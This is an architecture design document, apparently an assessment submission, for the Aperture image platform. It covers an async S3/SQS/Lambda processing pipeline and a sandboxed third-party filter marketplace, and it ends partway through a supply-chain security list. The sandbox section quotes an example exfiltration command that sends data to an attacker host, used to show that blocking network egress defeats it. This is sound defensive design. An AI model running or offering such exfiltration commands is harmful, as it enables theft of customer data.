# Aperture Architecture Assessment — Enhanced Submission

**Guiding principle:** Aperture already has a working serverless architecture. I evolve it with the least new machinery, keeping S3, the DynamoDB single-table model, and API Gateway, and changing only what a hard constraint forces. Decisions are argued on technical concerns (complexity, performance, scalability, maintainability, operability), not cost. **The async pipeline built in Scenario A is reused wholesale in Scenario B.**

---

## Scenario A: Bulk Processing Pipeline

### Important Facts (each drives specific decisions)

- **The 4.5MB and 30s limits are platform ceilings, not configuration.** 4.5MB ≈ Lambda's ~6MB synchronous invocation payload minus base64 inflation (~33%); 30s = API Gateway HTTP API integration timeout. They cannot be tuned away. → *Forces architecture change rather than reconfiguration (Decisions 1, 2).*

- **The workload is bulk and growing:** hundreds of images per batch, power users thousands, multi-step pipelines run minutes to hours, ~20% MoM growth. → *Rules out anything synchronous and demands horizontal scalability (Decision 2).*

- **Image bytes currently flow browser → API Gateway → Lambda.** This routing *is* the root cause of the size ceiling. → *Forces removing bytes from the request path (Decision 1).*

- **Pipeline steps are strictly sequential** (each consumes the previous output: edge-detect → blur → sharpen → color-correct). → *No intra-image parallelism exists; parallelism is only across images, which shapes the unit of work (Decision 4).*

- **Lambda caps: 15-min execution, 10GB memory.** → *Bounds how much work one execution can do and defines the trigger to graduate to Fargate/ECS (Decision 4).*

- **Images are independent units.** → *Makes image-as-unit processing and per-image failure isolation viable (Decisions 4, 5).*

- **The Proxy Lambda already filters; the `Image` entity already has a `status` field.** → *Extend existing compute and schema rather than introduce new datastore (all decisions).*

---

### Important Technical Decisions

#### Decision 1: Remove Image Bytes from Request Path (Direct-to-S3 Presigned Uploads)

**Problem:** The 4.5MB ceiling exists *because* images flow through API Gateway and Lambda. A batch of hundreds of large images cannot pass through a JSON request path bounded by an unraisable payload limit and a 30s timeout.

**Alternatives:**
- Multipart upload through API Gateway — still bounded by the same ceilings; adds client + server chunking logic.
- Stream bytes through Lambda — still bounded; burns Lambda execution time on pure I/O.
- **Client uploads directly to S3 via presigned URLs** — API never touches image bytes.

**Decision:** Client requests a batch; API returns N presigned URLs + image IDs; client uploads directly to S3 (parallelizable). A separate `POST /jobs` then enqueues processing.

**Rationale:** Removing the gateway from the data path eliminates the payload ceiling at its root (S3 objects scale to 5TB and S3 handles multipart natively), and decouples upload throughput from compute. It reuses an existing component — least new machinery. 

**Tradeoff accepted:** A two-step client flow (get URLs → upload → submit job) with added client-side concerns (CORS, upload retry/progress) in exchange for eliminating an otherwise-unfixable constraint. The alternative — keeping bytes in the request path — means hitting the ceiling immediately with no recourse.

**Security:** Short-TTL URLs (15 min) scoped to per-org key prefix (`org/{orgId}/uploads/{imageId}`); presigned POST adds `content-length-range` condition where a server-enforced size cap is required.

**Customer-visible contract:** This two-step flow becomes the external-facing upload API — customers integrate once, and it must remain stable. Any change (e.g., moving to batch manifest upload) requires a new API version (see Decision 7).

**Operationally:** The authoritative "upload complete" signal is the S3 `ObjectCreated` event, not a client callback (client can disconnect or lie). A client confirm call is UX-only. CloudWatch metrics track: presigned-URL request rate, S3 ObjectCreated event rate, time-to-first-upload-complete per batch, upload-to-job-submission gap (detects abandoned uploads).

**Pattern for the team:** Direct-to-S3 presigned upload becomes the standard pattern for all large-file ingestion. Any feature requiring multi-GB uploads (video processing, dataset uploads) should use this same flow rather than inventing alternatives.

---

#### Decision 2: Synchronous → Asynchronous Job Model on SQS + Lambda

**Problem:** Multi-step processing over hundreds of images takes minutes to hours — categorically incompatible with a 30s synchronous response. The browser cannot hold the connection. We need durable, horizontally scalable background processing with first-class retry and failure isolation.

**Alternatives:**
- **SQS + Lambda** — managed queue with native Lambda triggering, elastic concurrency, visibility timeouts, and dead-letter queues as first-class features.
- DynamoDB-as-queue with Lambda polling — requires custom polling loops; introduces poll-interval latency, wasted read capacity on empty polls, and hand-rolled visibility/locking logic that SQS provides natively. Rejected on operational complexity and reliability, not cost.
- Apache Kafka (MSK) — durable streaming with strong ordering, but ordering is irrelevant for independent images, and it adds a stateful cluster to operate (provisioning, patching, partition/consumer-group management) for no capability we need here.
- Step Functions — native per-step orchestration and visibility, but a 4-step linear, homogeneous pipeline doesn't need state-machine machinery; it adds a definition language and an orchestration surface for a problem a queue-consumer already solves.

**Decision:** `POST /jobs` returns `202 Accepted` + jobId immediately; images are enqueued to SQS; Lambda workers consume concurrently; client polls `GET /jobs/{jobId}` for status (webhooks added later as optional push).

**Rationale:** This is the canonical pattern for long-running work behind a request/response API: durable (survives client disconnect), elastically scalable (SQS+Lambda concurrency scales with queue depth — the property that carries the 20% MoM growth), and batch-native.

**Tradeoff accepted:** SQS Standard gives at-least-once delivery and no ordering — both fine here because images are independent and workers are made idempotent — in exchange for far higher throughput and simpler operations than FIFO or a streaming platform. Polling is accepted over push for v1 because it needs no customer endpoint and suits browser clients. An idempotency key on submission prevents a double-clicked batch from running twice.

**Customer-visible contract:** The 202 Accepted + jobId pattern with polling is the external API contract. Job status transitions (`pending` → `running` → `completed`/`partial_success`/`failed`) are terminal states customers depend on. A `completed` job never transitions to `failed`; this guarantee is load-bearing for customer retry logic.

**Operationally:** Every job and image carries a **correlation ID** through structured logs (`{jobId, imageId, orgId, correlationId}`), so one image's path is traceable end-to-end across Lambda invocations, SQS messages, and S3 events. Job state lives in a new `Job` item in the existing single table, and completion is detected via atomic counter updates (DynamoDB `ADD` on `completedCount` and `failedCount`) so concurrent workers can't race the "job done" transition. **CloudWatch alarms:** QueueDepth > threshold for 10 min (stalled processing), Age-of-oldest-message > 1 hour (backlog), DLQDepth > 0 (permanent failures surfaced).

**Pattern for the team:** This async job model becomes THE template for all multi-hour workflows. Any feature requiring long-running batch work (video encoding, dataset transformations, bulk exports) should follow this exact pattern: 202 Accepted + jobId, SQS orchestration, polling API, atomic completion counters.

---

#### Decision 3: Declarative Linear JSON Pipeline Specification

**Problem:** Customers must declare multi-step pipelines (apply filter A, then B, then C). We need a specification that is validatable, safe, and simple to execute — without inventing a workflow DSL or enabling arbitrary code.

**Alternatives:**
- **Declarative JSON array** of `{filter, params}` steps, executed in order.
- DAG-based workflow — nodes/edges allowing parallel branches.
- Code-as-configuration — customers write functions composing filters.

**Decision:** Declarative linear JSON pipeline, validated against a schema before enqueue.

```json
{
  "pipeline": [
    {"filter": "edge-detect", "params": {"threshold": 0.5}},
    {"filter": "blur", "params": {"radius": 2}},
    {"filter": "sharpen", "params": {"amount": 0.8}}
  ]
}
```

**Rationale:** The pipeline is inherently sequential (you can't sharpen before edge-detecting), so a DAG's parallel-branch capability solves a problem that doesn't exist — premature complexity.

**Tradeoff accepted:** Linear-only pipelines (no branching/conditionals) in exchange for a format that is trivially validatable and immediately understandable. Schema validation rejects unknown filters or invalid params *before* work is enqueued, turning a class of runtime failures into fast input-validation errors. Code-as-configuration is rejected outright: it means executing arbitrary customer code, which introduces the entire untrusted-execution problem (sandboxing, resource limits, isolation) — exactly the problem Scenario B exists to solve, and not one to take on for first-party pipeline definition.

**Customer-visible contract:** The JSON schema is the external contract customers integrate against. Schema is backward-compatible within a major version: new optional fields and new filter types can be added, but required params or renamed fields force a schema version bump. Customers can build tooling/UIs against the schema, so it must remain stable.

**Extensibility:** The schema can later grow conditionals/branching without changing the execution model — e.g., `{"if": "output.width > 1000", "then": [...]}`— but only when a real customer need emerges.

**Operationally:** Per-step execution logs identify which step failed, with input/output artifacts in S3 (`jobs/{jobId}/images/{imageId}/step-{N}-output.png`) for inspection. The params JSON-Schema lets us auto-render a marketplace config UI (Scenario B) for third-party filters.

**Pattern for the team:** Linear JSON pipeline with schema validation becomes the pattern for declarative workflows across the platform. Any feature requiring multi-step customer-defined flows (data transformations, approval chains) should use this same validatable-JSON approach.

---

#### Decision 4: Image as the Unit of Work (Whole Pipeline per Execution)

**Problem:** We must decide the unit of work: run an image through all 4 steps in one execution (image-as-unit) or checkpoint between steps and run each step as its own invocation (step-as-unit). This shapes failure handling, state management, and operational complexity.

**Alternatives:**
- **Image-as-unit** — one worker runs the full sequential chain for one image; intermediate results stay in memory; only the final image is persisted.
- Step-as-unit — each step is a separate invocation; intermediate results checkpointed to S3; failed steps retried individually. Requires a state store to track per-image step progress and orchestrate the chain.
- Hybrid (batch steps, e.g., 1–2 then 3–4) — a partial checkpoint to balance the two.

**Decision:** Image-as-unit.

**Rationale:** The steps are strictly sequential and the whole chain is short relative to Lambda's 15-min ceiling, so a transient failure can be handled by re-running the image from scratch.

**Tradeoff accepted:** On a retry I recompute the entire chain rather than resuming from a checkpoint — a small amount of wasted compute — in exchange for eliminating an entire class of complexity: no intermediate-state store, no partial-completion states (`"step 2 of 4 failed"`), no orphaned-intermediate cleanup, and a single clear unit of work for monitoring (one image = one message = one execution = one log stream). Step-as-unit's granular retry only pays off when a *single step* is expensive enough that recomputing predecessors is wasteful, or when the full chain risks exceeding Lambda's execution limit.

**Graduation triggers (stated explicitly):**
- **Move to step-as-unit / checkpointing** when one step becomes individually expensive (e.g., a heavy ML model that takes 10+ minutes alone), making full-chain retry wasteful.
- **Move workers from Lambda to Fargate/ECS** when a single image's full chain can exceed 15 minutes or needs >10GB memory. Neither holds for the current OpenCV pipeline (typical 4-step chain: 30–90 seconds, 512MB–1GB memory).

**Operationally:** One message per image in SQS. Worker logs are structured: `{jobId, imageId, step, duration, memoryUsed}`. Failed images surface as DLQ messages with the full context (which step failed, error message, input S3 key). This simple 1:1 mapping (message ↔ image) makes debugging trivial: find the DLQ message, inspect the S3 input, replay locally.

**Pattern for the team:** Image-as-unit is the default for short sequential chains (<10 min total). Step-as-unit is the escape hatch when individual steps justify checkpointing. Teams building similar batch workflows (PDF generation, data exports) should start with full-unit-per-message and graduate only when execution-time data forces it.

---

#### Decision 5: Per-Image Failure Isolation with Retry + DLQ

**Problem:** In a batch of hundreds of images, individual images will fail — corrupt files, unsupported formats, transient faults. Failing the whole batch on any single failure wastes all successful work and is operationally unacceptable at scale.

**Alternatives:**
- Fail the whole job on any error — simple but discards successful work.
- **Per-image isolation: SQS retry + dead-letter queue**, each image tracked independently.
- Circuit breaker / saga patterns — distributed-transaction machinery aimed at coordinated multi-service rollback, which this independent-per-image workload doesn't have.

**Decision:** Each image is an independent message with its own status. SQS retries transient failures (bounded by `maxReceiveCount = 3`); exhausted messages route to a DLQ and the image is marked `failed` with a reason. The job completes as **partial success** ("487 succeeded, 13 failed") with a "retry failed only" action.

**Rationale:** Independent images mean one corrupt file must not waste hundreds of successes.

**Tradeoff accepted:** Per-image state tracking and partial-success semantics instead of simple all-or-nothing, in exchange for resilience and recoverability. Crucially, **transient vs permanent failures are handled differently**: transient faults (throttling, timeouts) are retried up to 3 times; permanent faults (corrupt/unsupported image) fail fast with a reason rather than burning the retry budget. Workers detect permanent failures early (e.g., `PIL.UnidentifiedImageError` on load) and immediately mark the image as failed without consuming retries.

**Retries are safe because workers are idempotent by construction:** deterministic output for a given `(image, pipeline)` overwrites the same `processedS3Key`. No duplicate output artifacts; replay is always safe.

**Customer-visible contract:** Partial-success semantics are load-bearing. Customers depend on the job reporting "X succeeded, Y failed" with per-image failure reasons. This is the contract that lets customers build "retry failed only" UX rather than all-or-nothing resubmit.

**Operationally:** The DLQ is the debugging surface — inspect failed message, see the image ID and pipeline, download the S3 input, reproduce locally, fix (e.g., add format support), then replay the DLQ. **CloudWatch alarms:** DLQDepth > 10 triggers investigation (high failure rate suggests a platform issue, not just bad data). Per-org concurrency limits (reserved concurrency or per-tier SQS queues) ensure one tenant's large batch cannot starve others of worker capacity — the **noisy-neighbor isolation** mechanism.

**Pattern for the team:** Per-unit isolation with DLQ becomes the standard for all independent-unit batch work. Any workflow processing independent entities (users, orders, records) should use this same pattern: SQS message per unit, retries, DLQ, partial-success reporting.

---

#### Decision 6: Platform Operational Boundaries (API Versioning, Quotas, Availability)

**Problem:** The platform exposes an external-facing API that customers integrate with, build tooling around, and depend on for business operations. We must handle three related challenges: (1) **evolving the API contract** without breaking existing integrations, (2) **protecting platform capacity** from abusive or misconfigured tenants, and (3) **defining the availability promise** and DR strategy. These are not independent concerns — they're three facets of the same customer-facing contract about what the platform guarantees and how it evolves.

---

##### Part A: API Versioning Strategy (Contract Evolution)

**Alternatives:**
- **URL-path versioning** (`/v1/jobs`, `/v2/jobs`) — explicit, supports concurrent versions, standard for RESTful APIs.
- Header-based versioning (`Accept: application/vnd.aperture.v2+json`) — keeps URLs stable but is less visible and harder to debug.
- Query-param versioning (`/jobs?api_version=2`) — easy to test but pollutes URLs and is easy to omit by accident.
- No versioning / additive-only changes — *rejected:* eventually a non-additive change is required (e.g., changing `POST /jobs` payload structure), and unversioned breaking changes force a flag day for all customers.

**Decision:** URL-path versioning with `/v{N}/` prefix. The initial async API launches as `/v1/jobs` and `/v1/jobs/{jobId}`. Breaking changes ship as a new version path (`/v2/`) while v1 remains supported during a documented **sunset window** (minimum 12 months, extended for high-traffic integrations). **Additive, backward-compatible changes** (new optional fields, new endpoints) ship within the same version without incrementing. Version-support lifecycle: **Current** (latest, fully supported) → **Maintenance** (security/critical fixes only) → **Deprecated** (sunset date announced) → **Retired** (hard cutoff).

**What customers depend on (the contractual surface):**
- Request/response schemas, status codes, error formats, polling semantics
- Job state transitions (`pending` → `running` → `completed`/`partial_success`/`failed` are terminal; `completed` never transitions to `failed`)
- Presigned-URL upload flow (two-step: get URLs → upload → submit job)
- Idempotency guarantees (24-hour window: same idempotency key returns original jobId without reprocessing)

**Rationale:** URL-based versioning makes the contract explicit in every request — logs, traces, and error messages carry the version without needing to parse headers.

**Tradeoff accepted:** Version sprawl (multiple concurrent `/v1/`, `/v2/` implementations) and the operational cost of maintaining older versions during sunset, in exchange for **zero-disruption evolution** and the ability to fix early design mistakes without breaking existing customers. A 12-month sunset gives enterprise customers — who may have quarterly release cycles — time to migrate without emergency changes.

**Operationally:** Each version is a separate API Gateway stage with independent Lambda integrations, so rollout/rollback is per-version. Usage metrics per version guide sunset decisions (when v1 traffic drops to <5%, retirement is safe). **Documentation & client libraries:** each version has frozen API docs; the marketplace SDK pins a version and ships a migration guide with each major bump.

**Example breaking change requiring v2:** Moving from POST-per-image presigned URLs to batch-POST-with-manifest (single call returns URLs for all images + metadata). This changes the client integration flow, so it ships as `/v2/uploads`.

---

##### Part B: Rate Limiting and Quotas (Platform Protection)

**Alternatives:**
- **API Gateway request throttling** + per-org rate limits in DynamoDB with Lambda authorizer checks.
- No limits / rely on AWS account-level quotas — *rejected:* one tenant's spike exhausts shared Lambda concurrency or SQS throughput before AWS throttles kick in, causing noisy-neighbor failures.
- WAF rate-limiting only — *rejected:* operates on IP, not tenant identity, so can't enforce per-org quotas.
- Separate "internal" API with no limits — *rejected:* creates two surfaces to maintain, and an attacker who compromises internal credentials bypasses all controls.

**Decision:** **Tiered, per-org quotas** enforced at the API Gateway authorizer (before request processing):

| Tier       | Requests/sec | Jobs/hour | Images/job | Storage |
|------------|--------------|-----------|------------|---------|
| Free       | 10           | 100       | 50         | 5GB     |
| Pro        | 100          | 1000      | 500        | 50GB    |
| Enterprise | Custom       | Custom    | Custom     | Custom  |

Quotas live in the `Organization` DynamoDB item; the Lambda authorizer increments counters and rejects over-quota requests with **`429 Too Many Requests`** + `Retry-After` header. **Burst allowance:** up to 2× sustained rate for 60s (API Gateway burst bucket) to handle legitimate spikes. A **quota dashboard** in the customer UI shows current usage against limits.

**Commitment (customer-visible contract):** Limits are never *lowered* without 90-day notice; increases are silent. This one-way ratchet protects customers from surprise capacity reductions.

**Rationale:** Quotas are the mechanism that makes multi-tenancy safe — they prevent one customer's mistake or attack from exhausting the platform's capacity.

**Tradeoff accepted:** The operational cost of tracking and enforcing quotas (DynamoDB reads/writes on every request) and the UX friction of 429 errors, in exchange for **blast-radius containment**. Tiered quotas are the product's revenue lever (upsell to Pro for higher limits) *and* the operational protection (Enterprise customers get isolated reserved concurrency).

**Operationally:** Quota overruns trigger alerts; repeated 429s from an org suggest a misconfigured client (support outreach) or an attack (block + investigate). Enforcing at the *authorizer* means a quota-exceeded request never reaches job-creation logic — it's rejected before any writes, so it's cheaper and safer than post-processing rejection.

**Internal use:** Even internal tools (admin dashboards, monitoring) call the same versioned API and count against a dedicated "internal" org with high but finite quotas — no special bypass, so the API's observed behavior matches its documented limits.

**Pattern for the team:** Tiered per-org quotas enforced at the authorizer becomes the standard multi-tenancy protection pattern. Any API exposing shared resources (compute, storage, third-party API calls) should use this same enforcement point and tiered structure.

---

##### Part C: Multi-Region and Disaster Recovery (Availability Contract)

**Alternatives:**
- **Active-passive with cross-region replication** — S3 CRR, DynamoDB global tables, Lambda/API Gateway in standby region, Route 53 health-check failover.
- Active-active multi-region — *rejected for v1:* requires solving distributed writes to DynamoDB global tables with conflict resolution, cross-region SQS fan-out or regional queues with rebalancing, and cross-region presigned-URL handling (upload to us-east-1 S3 but process in eu-west-1?). The consistency/coordination complexity outweighs availability gains unless contractual SLAs demand it.
- Single-region with multi-AZ — default AWS HA, survives AZ failures but not region-wide outages. **Accepted for v1.**

**Decision:** **Single-region (us-east-1) with multi-AZ for v1**, with a documented regional failover runbook and monitoring for cross-region upgrade triggers. Multi-AZ gives 99.99% availability for most failure modes (AZ loss, individual service instances). **Graduate to active-passive** when aggregate customer SLAs or revenue at risk justify the operational cost — specifically, when 99.95% monthly uptime requirements (≤22 minutes downtime/month) make a 4-hour regional outage unacceptable, or when a post-mortem from a real incident shows the cost of downtime exceeded the cost to build active-passive.

**Active-passive design (graduation target):**
- S3 CRR for image data
- DynamoDB global tables (last-writer-wins for job metadata — acceptable because jobs are immutable post-creation)
- Lambda/API Gateway in secondary region with warm "blue" deployment
- Route 53 health-check failover
- **Presigned URLs are region-scoped:** on failover, new jobs use the secondary region's S3 bucket; in-flight jobs in the primary region either complete before cutover or are marked `failed` ("region unavailable") and replayed in the secondary.

**Customer-visible contract:** The API's documented SLA explicitly states regional scope and DR RTO/RPO — **setting expectations rather than implying guarantees we don't implement**. v1 SLA: "99.9% uptime within us-east-1; regional AWS outages may result in multi-hour downtime." This honesty prevents customers from architecting critical paths on false availability assumptions.

**Rationale:** Over-engineering DR before revenue or SLAs justify it wastes implementation and operational capacity on a problem that may never materialize.

**Tradeoff accepted:** Regional AWS outages (rare but multi-hour when they happen) result in platform downtime, in exchange for *not* operating a distributed multi-region write system from day one.

**Operationally (v1 runbook):** (1) Route 53 manual DNS cutover to standby region, (2) DynamoDB point-in-time restore to secondary region (RPO = up to 5 minutes), (3) Lambda redeploy from CI/CD to secondary, (4) customer notification of degraded mode. In active-passive, this becomes automatic via health checks.

**Graduation trigger is data-driven:** When contract SLAs (negotiated uptime guarantees) or post-mortem analysis (actual downtime cost > build cost) prove the need, we promote. Until then, we monitor but don't prematurely build.

---

**Coherence across A, B, C:** All three decisions answer the same question from different angles: *What does the platform promise externally, and how does it evolve those promises without breaking dependents?* Versioning lets the API contract evolve; quotas enforce the capacity contract; DR defines the availability contract. Together they form the **operational boundary** between Aperture and its customers.

---

## Scenario B: Third-Party Filter Marketplace

**Guiding principle:** *A third-party filter is structurally just a Scenario-A pipeline step that happens to be untrusted.* So I reuse the entire Scenario-A pipeline (async jobs, SQS+Lambda orchestration, presigned-S3 data plane, per-image isolation, metering) and add exactly three new things: a **sandbox**, a **contract**, and a **lifecycle**. Every decision below is downstream of one fact: untrusted code runs against customer images we are legally responsible for.

### Important Facts (each drives specific decisions)

- **A third-party filter = an untrusted Scenario-A pipeline step.** → *Reuse the whole pipeline; add only a sandbox, a contract, a lifecycle (scope-limiting decision).*

- **Third-party code is untrusted** — potentially malicious (data exfiltration, resource abuse) or merely buggy. Image-parsing libraries are frequently memory-unsafe (e.g., the ImageMagick "ImageTragick" RCE class), so *even non-malicious filters are a threat.* → *Makes runtime isolation the dominant constraint (Decision 1).*

- **Multi-tenant:** the same filter runs against many orgs' images; a filter must never reach another org's data, our secrets, our infrastructure, or the open network. → *Drives in-our-infra, egress-controlled, ephemeral, per-invocation isolation (Decision 1) and a no-ambient-authority contract (Decision 2).*

- **Customers depend on reproducible output** — a pipeline built on a filter version must produce identical results later. → *Forces immutable versioning + pinning (Decision 4).*

- **Marketplace requires per-execution accounting** for revenue share. The technical question is *where the usage signal can be trusted to originate.* → *Forces trusted-runtime metering (Decision 5).*

---

### Important Technical Decisions

#### Decision 1: Run Untrusted Code in a Sandbox We Control, with No Network Egress (the Security Boundary)

**Problem:** Untrusted code must process a customer's image without being able to exfiltrate that image, reach other tenants' data, touch our infrastructure, or abuse resources. This is the single most important decision; everything else is downstream.

**Alternatives:**
- **Call the developer's hosted endpoint / run developer's own function** — zero sandbox for us to operate, any language. *Rejected:* it ships a customer's (potentially sensitive) image **outside our trust boundary** to infrastructure we don't control, and inherits the developer's uptime and latency into our pipeline's reliability. Privacy is the decisive argument.
- **IAM / AWS sub-account boundaries around a Lambda** — *Rejected as the primary control, and this is the subtle trap:* IAM is an **authorization** boundary, not a **code-execution** boundary. It restricts which AWS APIs the code may call; it does **nothing** to stop malicious code from reading the image it was legitimately handed and exfiltrating it over the function's default internet egress. A per-filter sub-account also doesn't scale to a marketplace (AWS account-creation limits) and adds cross-account operational complexity. Sub-accounts are defense-in-depth *around* a sandbox, never the sandbox itself.
- **Hardened, network-isolated container** (gVisor / Firecracker-backed) — any language, kernel-level syscall/resource confinement, no egress, ephemeral. *Chosen for v1.*
- **WASM / V8 isolates** — strongest default-deny isolation and densest multi-tenancy, but forces compile-to-WASM, has immature native image-library support (OpenCV-to-WASM is heavy), and restricts syscalls/process model in ways that hurt native image-processing performance. *Held as a future direction, not v1.*
- **Nitro Enclaves (full microVM + attestation)** — strongest isolation with memory encryption/attestation, but the attestation/no-network model is aimed at protecting secrets *from the operator*, which isn't our threat; over-built unless a specific regulatory mandate appears.

**Decision:** Execute every third-party filter in a **hardened, network-isolated sandbox in our own infrastructure** — v1 = containers on isolated compute (Fargate, microVM-backed), with:
- **No network egress** (deny-all at the network layer, so the code physically cannot open a socket to the internet)
- **Read-only filesystem, non-root user, dropped Linux capabilities**
- Hard **CPU/memory/wall-clock limits** (CPU: 2 vCPU, memory: 4GB, timeout: 5 min — configurable per filter via manifest resource hints)
- **Ephemeral** environment destroyed after a single invocation

The sandbox receives image data via the *same scoped presigned-S3 mechanism from Scenario A* — a short-TTL GET for exactly one input object and a PUT for one output object, with **no standing AWS credentials**.

**Rationale:** Keeping execution inside our trust boundary is what keeps the customer's image from leaving it — the decisive technical argument against both hosted-endpoint and IAM-only models. **The sandbox is the security boundary; code review is only defense-in-depth**, because arbitrary code cannot be reliably audited (this is exactly Figma's hard-won conclusion after sandbox-escape vulnerabilities, and the model AWS uses for Lambda/Fargate via Firecracker microVMs).

**Why each layer matters:**
- **No-egress** defeats exfiltration — not trust, not review. Even if the code tries `curl attacker.com/exfil`, it fails at the network layer.
- **Ephemeral + per-invocation** defeats cross-tenant leakage and persistence. Filter A processing Org 1's image cannot leave state for Filter A processing Org 2's image.
- **Hard resource limits** defeat cryptomining/fork-bombs/infinite loops. A filter that spawns 1000 processes or allocates 50GB memory hits the limit and is killed.

**Tradeoff accepted:** I take on the implementation and operational weight of running a sandbox fleet (image build pipeline, warm pools for latency, resource enforcement) in exchange for not exporting customer data and not inheriting third-party availability. Containers are chosen over WASM for v1 because any-language + mature native image libraries lowers developer friction and drives marketplace adoption; I'd move toward WASM when denser multi-tenancy or stronger default-deny isolation outweighs that reach.

**Blast-radius / defense-in-depth:** Even if the sandbox is escaped (kernel vulnerability, container breakout), no-egress + no-standing-credentials + ephemeral host + per-invocation S3 scoping mean a successful escape still cannot reach the network or another tenant's data. The attacker would need to chain: (1) escape sandbox, (2) escalate to host, (3) somehow exfiltrate via side-channel (e.g., DNS), and (4) correlate the exfiltrated data with a specific tenant — all before the host is destroyed 5 minutes later. This layered defense makes the attack surface prohibitively small.

**Operationally:** Every invocation emits a **structured record** to an append-only log (DynamoDB or Kinesis):
```json
{
  "filterId": "blur",
  "version": "1.2.3",
  "orgId": "org-abc",
  "imageId": "img-123",
  "jobId": "job-456",
  "inputS3Key": "org/org-abc/uploads/img-123.png",
  "outputS3Key": "jobs/job-456/images/img-123/blur-1.2.3-output.png",
  "resourceUsage": {"cpu": "1.2s", "memory": "256MB"},
  "exitStatus": "success",
  "exitCode": 0,
  "duration": 1847,
  "timestamp": "2026-06-12T14:23:45Z",
  "correlationId": "trace-789"
}
```

This record is simultaneously: (1) the debugging surface (find failed invocations, inspect inputs), (2) the metering source (bill customers, pay developers), and (3) the anomaly detection signal (repeated failures, resource spikes, unusual patterns). CloudWatch alarms on: per-filter failure rate >10%, per-filter avg CPU >90% (possible cryptomining), per-filter p99 duration >4.5 min (risk of timeout). These anomalies feed into the kill-switch decision (Decision 4).

**Pattern for the team:** Network-isolated sandbox with no-egress + ephemeral + per-invocation scoping becomes the pattern for all untrusted code execution. Any feature requiring customer-supplied code (webhooks, custom validators, data transforms) should use this same hardened-container approach.

---

#### Decision 2: A Narrow Filter Contract — Pure Transform, No Ambient Authority

**Problem:** Arbitrary code must plug into the pipeline deterministically while presenting the smallest possible attack surface.

**Alternatives:**
- **Pure-transform contract**: the runtime injects the input image + validated params at known locations inside the sandbox; the filter writes output to a known location and exits with a structured status. No network, no request context, no tenant identity, no AWS SDK calls by the filter itself.
- Developer-implements-`process(s3_url, params)` that does its own S3 download/upload via the AWS SDK — *rejected:* handing the filter live S3 URLs and SDK access re-opens the egress/credential surface Decision 1 just closed, and couples every filter to AWS.
- HTTP endpoint contract — forces developers to run a server, adds a network hop, and (again) implies the code is reachable on a network.
- Event-driven (SNS) / gRPC contracts — add subscription management or schema/protobuf machinery and are harder to trace for a simple request/response transform.

**Decision:** A **pure, stateless single-image transform** contract. The *runtime* (trusted) handles all S3 I/O and hands the filter only bytes + validated params inside the sandbox; the filter never sees a URL, a credential, the network, or the tenant's identity.

**The contract in detail:**

**Inputs (injected by trusted runtime into sandbox filesystem):**
- `/input/image.png` — the image bytes (not a URL, not an S3 key)
- `/input/params.json` — validated params matching the filter's JSON-Schema

**Outputs (written by filter):**
- `/output/result.png` — the processed image
- `/output/status.json` — structured status (success/failure + reason)
- Exit code (0 = success, non-zero = failure)

**Manifest (declared by developer, enforced by platform):**
```json
{
  "name": "blur",
  "version": "1.2.3",
  "hostContractVersion": "v1",
  "supportedFormats": ["png", "jpeg", "webp"],
  "params": {
    "type": "object",
    "properties": {
      "radius": {"type": "number", "minimum": 0, "maximum": 100}
    },
    "required": ["radius"]
  },
  "resourceHints": {"cpu": "2", "memory": "2GB", "timeout": "120s"}
}
```

**What the filter NEVER sees:**
- ❌ Network access (no sockets, no DNS)
- ❌ S3 URLs or AWS credentials
- ❌ Tenant/org identity (prevents leaking "who the customer is" to developers)
- ❌ Job context (jobId, batch size, other images)
- ❌ Request metadata (API caller, IP address)

**Rationale:** The narrowest possible contract is the smallest attack surface and composes as just-another-Scenario-A-pipeline-step.

**Tradeoff accepted:** The rigid contract rules out filters that need external data (e.g., "fetch font from URL for watermarking") or cross-image state (e.g., "normalize brightness across entire batch"), in exchange for a surface small enough to actually secure. Statelessness keeps retries/idempotency on *our* side, not the developer's.

**Why withholding tenant identity matters:** If filters knew which org they were processing for, a malicious developer could embed org-specific backdoors or exfiltrate metadata via side-channels ("CPU usage pattern encodes orgId"). Withholding identity makes every invocation indistinguishable from the filter's perspective.

**The params JSON-Schema is load-bearing:**
- **Pre-invocation validation:** Platform validates params *before* invoking untrusted code, turning bad input into a fast rejection (no sandbox startup cost wasted).
- **Auto-rendered UI:** Marketplace config UI is auto-generated from the schema — developers get a config form "for free."
- **Backward compatibility checking:** Migration tool validates that `blur@2.0.0`'s params schema is a superset of `blur@1.2.3`'s schema before offering auto-migration.

**Output is validated on the trusted side** (size cap: 50MB, format check: matches `supportedFormats`, dimension sanity: width/height < 50k pixels) before the result is accepted — never trust the filter's self-description of what it produced. A filter claiming to output PNG but actually writing a 500MB tar.gz bomb is rejected.

**Developer-visible contract:** This pure-transform interface is the external contract third-party developers integrate against. It must remain stable across platform evolution, which is why host-contract is versioned separately from filters (see Decision 4).

**Pattern for the team:** Pure-transform with no ambient authority becomes the pattern for all plugin systems. Any feature requiring untrusted extensions (webhook handlers, data validators, custom exporters) should use this same inject-input-collect-output approach with no credentials or context leaked.

---

#### Decision 3: Multi-Language Support via the Sandbox Image, Not the Lambda Runtime

**Problem:** Developers prefer different languages (Python/OpenCV, Node, Go, Rust, and performance-focused C/C++). The execution model must accommodate this without weakening isolation.

**Alternatives:**
- Restrict to Lambda's native runtimes — excludes C/C++ and arbitrary binaries, the exact performance-sensitive cases image developers care about, and (critically) Lambda-as-isolation reintroduces the egress problem from Decision 1.
- **Developer-provided code built into our hardened sandbox base image** — any language/binary, isolation preserved.
- WASM-only — universal target but immature native image-lib support.

**Decision:** Developers supply source or binary that we **build from our hardened base image** into the sandbox; any language is supported because the isolation lives in the sandbox, not the language runtime.

**Build pipeline:**
1. Developer submits source + manifest (via CLI: `aperture filter publish`)
2. Platform builds a Docker image FROM our hardened base (Ubuntu 22.04 minimal, hardened kernel, read-only fs)
3. Developer's code/deps installed on top
4. Image tagged `{filterId}:{version}` and pushed to ECR
5. Image is immutable once published

**Rationale:** Because Decision 1 already runs everything in a network-isolated container, language support is essentially free — a C++ filter is as isolated as a Python one. The isolation boundary is the container, not the language runtime.

**Tradeoff accepted:** We own a build pipeline and a base image (and constrain developers to build *from* it rather than shipping arbitrary prebuilt images) in exchange for unlimited language support *and* a controlled supply chain. Building from our base — rather than accepting an arbitrary developer Docker image — shrinks supply-chain risk because we control: (1) the OS and kernel (patched for CVEs), (2) the runtime libraries (vetted versions of Python/Node/etc.), and (3) the injected harness (the code that enforces the contract).

**Supply-chain security:** If we accepted arbitrary developer images, a developer could:
- Embed a backdoor in the base OS
- Include vulnerable dependencies
- Ship a pre-compromised runtime
- Hide malicious code in image layers

